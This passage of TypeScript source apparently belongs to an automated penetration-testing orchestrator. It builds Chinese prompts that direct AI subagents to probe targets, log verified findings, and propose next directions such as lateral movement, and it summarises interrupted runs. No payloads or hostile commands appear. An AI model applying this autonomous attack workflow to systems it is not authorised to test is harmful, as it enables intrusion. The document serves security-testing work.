        "- 若深挖途中附带发现全新的未测绘功能或接口，只需将其作为独立 `surface/<功能或接口>` 事实落库（`basedOn` 指向发现依据）并简要说明特征；调度器会为新接口另行派生 BFS Subagent 并行快筛，本 Agent 继续专注当前 DFS 主线。",
      ].join("\n"),
    );
  }

  if (input.recommendedSkills && input.recommendedSkills.length > 0) {
    parts.push(
      [
        "## 本分支强匹配技能（先读后做，且必须跟到 references）",
        "检测到当前分支直接命中以下专业 Skill；**严禁跳过规范只凭手工枚举几十条路径/字典即尝试或下负结论**。执行相关探测或批量脚本前，必须按两步履行约定：(1) **先 `read` 读取对应 `SKILL.md`** 定位与当前 primitive 对应的章节；(2) 若该章节指向 `references/<x>.md` 或 `scripts/<y>`，**必须继续 `read`／执行**，再动手写脚本。`SKILL.md` 只是索引，不带 CLI 参数、波次大小与 Oracle 标定；只读了 `SKILL.md` 就自建等价脚本视为未履约：",
        ...input.recommendedSkills.map(
          (skill) => `- \`${skill.name}\`: 先 \`read("${skill.skillMdPath}")\`（${skill.reason}）`,
        ),
      ].join("\n"),
    );
  }

  if (input.siblingPossibilities && input.siblingPossibilities.length > 0) {
    parts.push(
      [
        "## 同任务并发与待命方向（勿重复声明或越界撞车）",
        "- 请专注当前分支指派的切入点；若当前假设受阻，直接记录 `negative/*` 收工，**不要顺手转去测试已被下方兄弟分支认领的同目标漏洞面**；收工 JSON `possibilities` 仅声明与下方正交的新攻击面或新目标。",
        ...input.siblingPossibilities.slice(0, 14).map((sibling) => {
          const tag = sibling.status === "running" ? "运行中" : "待命";
          const targetSuffix = sibling.targetLabel ? ` [目标: ${sibling.targetLabel}]` : "";
          return `- [${tag}] \`${sibling.id.slice(0, 8)}\` (${sibling.path || "general"})${targetSuffix}`;
        }),
      ].join("\n"),
    );
  }

  parts.push(
    [
      `## 你的任务\n\n${input.possibility.description}`,
      `工作目录: ${input.workspace}${input.sharedArtifactsDir ? ` | 共享证据目录: ${input.sharedArtifactsDir}` : ""}`,
    ].join("\n"),
  );

  return parts.join("\n\n");
}

export type InterruptedStopReason =
  | "timeout"
  | "supervisor_stalled"
  | "supervisor_terminated"
  | "turn_budget_exhausted"
  | "task_time_budget_exhausted"
  | "task_hard_time_budget_exhausted"
  | "task_soft_cost_budget_exhausted"
  | "task_cost_budget_exhausted"
  | "task_stopped";

export interface InterruptedSummaryPromptInput {
  possibility: Possibility;
  taskId: string;
  stopReason: InterruptedStopReason;
  knownFacts: Fact[];
  assets: PromptAsset[];
  goals: Goal[];
  messages: AgentTranscriptMessage[];
  progressEntries: ProgressEntry[];
  lastText?: string;
}

/**
 * Determine whether an interrupted/timed-out Subagent produced enough execution
 * history to warrant a post-interruption Fact summarization pass.
 */
export function hasInterruptedHistory(input: {
  messages: AgentTranscriptMessage[];
  progressEntries: ProgressEntry[];
  lastText?: string;
}): boolean {
  if (input.progressEntries.length > 0) return true;
  const trimmedLast = input.lastText?.trim() ?? "";
  if (trimmedLast.length > 0 && trimmedLast !== "{}") return true;
  return input.messages.some((message) => {
    if (message.role === "toolResult") return true;
    if (message.role !== "assistant") return false;
    return message.blocks.some((block) => {
      if (block.type === "toolCall") return true;
      if (block.type === "text") {
        const trimmed = block.text.trim();
        return trimmed.length > 0 && trimmed !== "{}";
      }
      return false;
    });
  });
}

/**
 * Build a read-only summarization prompt to distill verified intermediate findings
 * from an interrupted/timed-out Subagent transcript into candidate Facts.
 */
export function buildInterruptedSummaryPrompt(input: InterruptedSummaryPromptInput): string {
  const parts: string[] = [
    [
      "你是安全探索总结 Agent。请从被中断 Subagent 的历史记录中提炼**已通过输出明确验证的客观中间发现**为 Fact，避免后续重复探测。",
    ].join("\n"),
  ];

  parts.push(
    [
      "## 提炼规则 (宁可少一条，不可脏一条)",
      `- 仅写命令/输出中明确证实的新发现（未验证猜测与计划勿写）；已记录事实或等价复测不重复写入；多次实测均失败且可明确排除的方向写入 \`negative/<path>\` 注明原因；\`path\` 默认沿用 \`${input.possibility.path || "recon"}\`。`,
      "- 仅在有确切切入点时声明 `possibilities`；无新验证事实时 `facts`/`possibilities` 均返回 `[]`（禁虚构）。",
    ].join("\n"),
  );

  parts.push(renderSubmissionRules(input.taskId));

  if (input.goals.length > 0) {
    parts.push(
      [
        "## 未达成目标 (勿猜测已满足)",
        ...input.goals.map(
          (goal) =>
            `- [${goal.id}] ${goal.description}${goal.criteria ? `（${goal.criteria}）` : ""}`,
        ),
      ].join("\n"),
    );
  }

  if (input.knownFacts.length > 0) {
    const keptFacts = selectSteppedTail(input.knownFacts, 120, 20);
    parts.push(["## 已知事实 (勿重复)", ...keptFacts.map(renderFact)].join("\n"));
  }

  if (input.assets.length > 0) {
    parts.push(["## 资产 (Asset)", ...sortPromptAssets(input.assets).map(renderAsset)].join("\n"));
  }

  parts.push(
    `## 被中断任务信息\n中断原因: ${describeStopReason(input.stopReason)} | 原方向 (${input.possibility.path || "default"}): ${input.possibility.description}`,
  );

  if (input.progressEntries.length > 0) {
    parts.push(["## 过程记录", formatProgressEntries(input.progressEntries)].join("\n"));
  }

  const transcript = formatTranscriptForSummary(input.messages);
  if (transcript) {
    parts.push(["## 执行历史", transcript].join("\n"));
  }

  const trailingText = extractDistinctTrailingText(input.messages, input.lastText);
  if (trailingText) {
    parts.push(["## 中断前输出", truncateSummaryText(trailingText, 6_000)].join("\n"));
  }

  return parts.join("\n\n");
}

function renderDiscoverySubmissionRules(taskId: string): string {
  return [
    "## 输出格式",
    `- 当前任务 \`task_id\`: \`${taskId}\`；仅在确有高价值下一步时在 \`possibilities\` 提出 1–2 个方向（\`from\` 引用前 8 位 fact id 或 \`record_fact\` 返回的 id，可选附带 \`cost_profile\`），避免把同一接口变体拆成零碎分支。仅在缺少真实外部前置条件（如缺凭据/会话/网络可达性）时才标 \`preconditions_met: false\`（仅需自身分析、解码或调工具即可推进的步骤应标 \`true\`，并优先拆出独立的 \`single_target\` 验证步而非捆成重型多步长链）。**受阻于前置时，把 1–2 个方向名额优先给「去取前置」的那条**：若结论是「已确认可达的 Sink 因缺会话/样本/凭据而无法验证」，则声明一条 \`prereq/<目标>\` 方向去主动获取该前置，并保留原 Sink 方向待前置到位后复跑，**不要用 \`negative/*\` 直接结题**。`,
    "- 同类变体尽量在单次脚本中批量验证并直接给出结论；外层边界拦截（`blocked/edge`、`infra/rate-limit`）与目标本体否定（`negative/*`）分开记录。",
    "- 发现应已通过 `record_fact` 实时落库；最终回复**只包含 JSON**（无新内容则数组留空）：",
    "```json",
    '{ "facts": [], "possibilities": [{ "from": ["fact_id"], "description": "...", "path": "lateral/host-b", "cost_profile": { "expected_cost": "easy", "scope": "single_target", "need_bruteforce": false, "need_heavy_analysis": false, "estimated_turns": "few", "preconditions_met": true, "requires_state_mutation": false, "requires_external_dependency": false, "reproducibility": "high", "direct_signal_strength": "medium", "goal_proximity": "pivot" } }] }',
    "```",
  ].join("\n");
}

function renderSubmissionRules(taskId: string): string {
  return [
    "## 输出格式",
    `- task_id: \`${taskId}\`；\`facts\` 仅放可独立复核的客观结论（\`path\` 显式分类，如 \`recon/host-a\`）；\`possibilities.from\` 引用前 8 位 fact id 或 \`sha256(task_id + "\\0" + content)\`（可选附 \`cost_profile\`）。`,
    "- 最终回复**只包含 JSON**（无新结论均返回空数组）：",
    "```json",
    '{ "facts": [{ "content": "...", "path": "recon/host-a", "asset": "asset_id", "product": "nginx", "version": "1.24.0", "banner": "Welcome to nginx!" }], "possibilities": [{ "from": ["fact_id"], "description": "...", "path": "lateral/host-b", "cost_profile": { "expected_cost": "middle", "scope": "single_target", "need_bruteforce": false, "need_heavy_analysis": false, "estimated_turns": "few", "preconditions_met": true, "requires_state_mutation": false, "requires_external_dependency": false, "reproducibility": "medium", "direct_signal_strength": "medium", "goal_proximity": "pivot" } }] }',
    "```",
  ].join("\n");
}

function describeStopReason(reason: InterruptedStopReason): string {
  switch (reason) {
    case "timeout":
      return "执行超时 (timeout)";
    case "supervisor_stalled":
      return "长时间无进展被督导回收";
    case "supervisor_terminated":
      return "路线重叠被督导终止";
    case "turn_budget_exhausted":
      return "连续多步未产出新 Fact 触发收敛回收";
    case "task_time_budget_exhausted":
      return "已达到任务软时间预算，暂存进度并准备重新入列";
    case "task_hard_time_budget_exhausted":
      return "已达到任务硬时间预算上限，强制终止探索并沉淀已有发现";
    case "task_soft_cost_budget_exhausted":
      return "已达到任务软费用/Token 预算，暂存进度并准备重新入列";
    case "task_cost_budget_exhausted":
      return "已达到任务硬费用/Token 预算上限，终止探索";
    case "task_stopped":
      return "任务被手动停止";
  }
}

function formatProgressEntries(entries: ProgressEntry[]): string {
  const rendered = entries.map((entry) => {
    const lines = [`- [${entry.phase}] 目标: ${entry.goal}`];
    if (entry.excluded?.length) lines.push(`  已排除: ${entry.excluded.join(", ")}`);
    if (entry.evidence?.length) lines.push(`  证据: ${entry.evidence.join(", ")}`);
    if (entry.next) lines.push(`  下一步: ${entry.next}`);
    return lines.join("\n");
  });
  return truncateSummaryText(rendered.join("\n"), 8_000, true);
}

function formatTranscriptForSummary(messages: AgentTranscriptMessage[], maxChars = 48_000): string {
  const entries: string[] = [];

  for (let i = 0; i < messages.length; i++) {
    const msg = messages[i]!;
    if (msg.role === "system") continue;
    // The initial user message is the full discovery prompt itself, not agent history.
    if (msg.role === "user" && i === 0) continue;

    if (msg.role === "user") {
      const texts = extractTextFromBlocks(msg);
      if (texts) {
        entries.push(`[追加指令]\n${truncateSummaryText(texts, 2_000)}`);
      }
      continue;
    }

    if (msg.role === "assistant") {
      const chunks: string[] = [];
      for (const block of msg.blocks) {
        if (block.type === "text") {
          const trimmed = block.text.trim();
          if (trimmed && trimmed !== "{}") {
            chunks.push(truncateSummaryText(trimmed, 4_000));
          }
        } else if (block.type === "toolCall") {
          chunks.push(
            `[调用工具 ${block.name}] ${truncateSummaryText(JSON.stringify(block.arguments), 1_000)}`,
          );
        }
      }
      if (msg.errorMessage) {
        chunks.push(`[助手错误] ${truncateSummaryText(msg.errorMessage, 1_000)}`);
      }
      if (chunks.length > 0) {
        entries.push(`[Assistant]\n${chunks.join("\n")}`);
      }
      continue;
    }

    if (msg.role === "toolResult") {
      const body = extractTextFromBlocks(msg);
      const header = `[工具结果 ${msg.toolName ?? "tool"}${msg.isError ? " ERROR" : ""}]`;
      const details = [
        body ? truncateSummaryText(body, 3_000) : "",
        msg.errorMessage ? `Error: ${truncateSummaryText(msg.errorMessage, 1_000)}` : "",
      ]
        .filter(Boolean)
        .join("\n");
      if (details) {
        entries.push(`${header}\n${details}`);
      }
    }
  }

  if (entries.length === 0) return "";

  const kept: string[] = [];
  let total = 0;
  let omitted = 0;
  for (let i = entries.length - 1; i >= 0; i--) {
    const chunk = entries[i]!;
    if (total > 0 && total + chunk.length + 2 > maxChars) {
      omitted = i + 1;
      break;
    }
    kept.push(chunk);
    total += chunk.length + 2;
  }
  kept.reverse();

  const joined = kept.join("\n\n");
  if (omitted > 0) {
    return `[... 已省略早期 ${omitted} 条交互记录 ...]\n\n${joined}`;
  }
  return joined;
}

function extractTextFromBlocks(message: AgentTranscriptMessage): string {
  return message.blocks
    .filter((block): block is { type: "text"; text: string } => block.type === "text")
    .map((block) => block.text.trim())
    .filter(Boolean)
    .join("\n");
}

function extractDistinctTrailingText(
  messages: AgentTranscriptMessage[],
  lastText?: string,
): string {
  const trimmed = lastText?.trim() ?? "";
  if (!trimmed || trimmed === "{}") return "";
  for (let i = messages.length - 1; i >= 0; i--) {
    const msg = messages[i]!;
    if (msg.role !== "assistant") continue;
    const msgText = extractTextFromBlocks(msg);
    if (msgText === trimmed) return "";
    break;
  }
  return trimmed;
}

function truncateSummaryText(text: string, limit: number, keepTail = false): string {
  if (text.length <= limit) return text;
  if (keepTail) {
    return `… [truncated ${text.length - limit} chars]\n${text.slice(text.length - limit)}`;
  }
  return `${text.slice(0, limit)}\n… [truncated ${text.length - limit} chars]`;
}

function renderFact(fact: Fact): string {
  const asset = fact.assetId ? ` [asset:${fact.assetId}]` : "";
  const dynamicTag = fact.dynamic ? " [dynamic]" : "";
  return `- \`${fact.id.slice(0, 8)}\` (${fact.path})${dynamicTag}${asset}: ${fact.content}`;
}

/**
 * Select up to `maxItems` trailing items while stepping the drop offset in fixed
 * multiples of `stride` rather than shifting 1-by-1.
 *
 * Prevents a rolling `.slice(-maxItems)` window from changing element 0 on every
 * single Fact append once `items.length > maxItems`, preserving KV prompt cache
 * prefixes across up to `stride` consecutive additions.
 */
export function selectSteppedTail<T>(
  items: readonly T[],
  maxItems: number,
  stride = Math.max(1, Math.min(20, Math.floor(maxItems / 4))),
): T[] {
  if (maxItems <= 0 || items.length === 0) return [];
  if (items.length <= maxItems) return [...items];
  const safeStride = Math.max(1, Math.min(maxItems, stride));
  const dropCount = Math.ceil((items.length - maxItems) / safeStride) * safeStride;
  return items.slice(dropCount);
}

/**
 * Truncate a growing log tail in stepped increments aligned to newline
 * boundaries so small appends keep the starting prefix byte-identical for caching.
 */
export function sliceProgressTailStable(
  text: string,
  maxChars: number,
): { text: string; truncated: boolean } {
  if (maxChars <= 0) return { text: "", truncated: text.length > 0 };
  if (text.length <= maxChars) return { text, truncated: false };
  const stride = Math.max(200, Math.floor(maxChars / 3));
  const minDrop = text.length - maxChars;
  const steppedDrop = Math.min(text.length, Math.ceil(minDrop / stride) * stride);
  const nextNewline = text.indexOf("\n", steppedDrop);
  const start = nextNewline !== -1 && nextNewline + 1 < text.length ? nextNewline + 1 : steppedDrop;
  return { text: text.slice(start), truncated: start > 0 };
}

/** Order active/alive assets before stopped historical container assets, deterministically. */
export function sortPromptAssets<
  T extends { id?: string; name?: string; meta?: Record<string, unknown> },
>(assets: readonly T[]): T[] {
  return [...assets].sort((a, b) => {
    const aStopped = a.meta?.["container_status"] === "stopped";
    const bStopped = b.meta?.["container_status"] === "stopped";
    if (aStopped !== bStopped) return aStopped ? 1 : -1;
    if (a.id && b.id && a.id !== b.id) return a.id.localeCompare(b.id);
    if (a.name && b.name && a.name !== b.name) return a.name.localeCompare(b.name);
    return 0;
  });
}

const MAX_PROMPT_BANNER_CHARS = 120;

export function renderAsset(asset: PromptAsset): string {
  const product = typeof asset.meta?.["product"] === "string" ? asset.meta["product"].trim() : "";
  const version = typeof asset.meta?.["version"] === "string" ? asset.meta["version"].trim() : "";
  const rawBanner =
    typeof asset.meta?.["banner"] === "string" ? normalizeAssetBanner(asset.meta["banner"]) : "";
  const banner =
    rawBanner.length > MAX_PROMPT_BANNER_CHARS
      ? `${rawBanner.slice(0, MAX_PROMPT_BANNER_CHARS - 1)}…`
      : rawBanner;
  const containerStatus =
    typeof asset.meta?.["container_status"] === "string" ? asset.meta["container_status"] : "";
  const effectiveState = containerStatus === "stopped" ? "stopped" : asset.state;
  const components = normalizeAssetComponents(asset.meta?.["components"])
    .filter((c) => !product || c.name.toLowerCase() !== product.toLowerCase())
    .map(formatAssetComponent);
  const enriched = summarizeAssetEnrichmentMeta(asset.meta);
  const fingerprint = [product, version].filter(Boolean).join(" ");
  const containerTag = containerStatus === "stopped" ? " [已停用旧容器]" : "";
  const compTag = components.length > 0 ? ` [components: ${components.join(", ")}]` : "";
  const portTag =
    enriched.ports.length > 0 ? ` [ports: ${enriched.ports.slice(0, 8).join(", ")}]` : "";
  const urlTag =
    enriched.urls.length > 0 ? ` [urls: ${enriched.urls.slice(0, 4).join(", ")}]` : "";
  const verifiedCveTag =
    enriched.verifiedCves.length > 0
      ? ` [verified-cve: ${enriched.verifiedCves.slice(0, 6).join(", ")}]`
      : "";
  return `- [${asset.id}] ${asset.kind} ${asset.name} (${effectiveState})${containerTag}${fingerprint ? ` [${fingerprint}]` : ""}${compTag}${portTag}${urlTag}${verifiedCveTag}${banner ? ` [banner: ${banner}]` : ""}`;
}
